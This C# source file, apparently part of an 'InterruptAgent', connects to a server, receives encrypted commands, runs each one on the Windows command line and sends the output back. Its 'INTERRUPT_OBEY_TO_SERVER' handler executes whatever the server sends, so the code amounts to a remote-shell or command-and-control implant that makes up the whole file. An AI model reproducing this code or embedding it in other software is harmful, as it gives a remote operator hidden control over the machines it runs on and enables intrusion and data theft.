using System.Diagnostics;
using System.Text;
using Crypto;
using Network;
using SystemLibrary;
namespace InterruptAgent
{
    public class InterruptHandle
    {
        public static bool StartUpCheckForInterrupts(Net net) {

            MessageFormating MF = new MessageFormating();
            net.SendEncryptedStringToServer("INTERRUPT_TEST");
            try
            {
                string output = SystemFunctions.RunCommandOnCMD(Encoding.UTF8.GetString(net.GetSymmetricKey().DecryptWithBase64(MF.ConvertToReadableMessage(net.ReceiveMessageToString()))));

                Console.WriteLine(output);

                net.SendEncryptedStringToServer(output);
                net.SendEncryptedStringToServer("INTERRUPT_TEST_WAIT_FOR_CONFIRM");
                if (net.ReceiveDecryptedMessageToString() == "INTERRUPT_SERVER_CONFIRM")
                {
                    Console.WriteLine("INTERRUPT_SERVER_CONFIRM");
                    return true;
                }
                else
                    return false;
            }
            catch
            {
                net.SendEncryptedStringToServer("INTERRUPT_TEST_FAIL");
                Console.WriteLine("INTERRUPT_TEST_FAIL");
                return false;
            }
        }
        public static void CheckForInterrupts(Net net, SymmetricKey Skey)
        {
            MessageFormating MF = new MessageFormating();
            string msg = Encoding.UTF8.GetString(Skey.DecryptWithBase64(MF.ConvertToReadableMessage(net.ReceiveMessageToString())));
            switch (msg) {
                
                case "INTERRUPT_OBEY_TO_SERVER":
                    string command = Encoding.UTF8.GetString(Skey.DecryptWithBase64(MF.ConvertToReadableMessage(net.ReceiveMessageToString())));
                    net.SendEncryptedStringToServer(SystemFunctions.RunCommandOnCMD(command));
                    break;

                default:
                    net.SendStringToServer("INTERRUPT_DONT_EXIST");
                    break;
            }   
        } 
    }
}
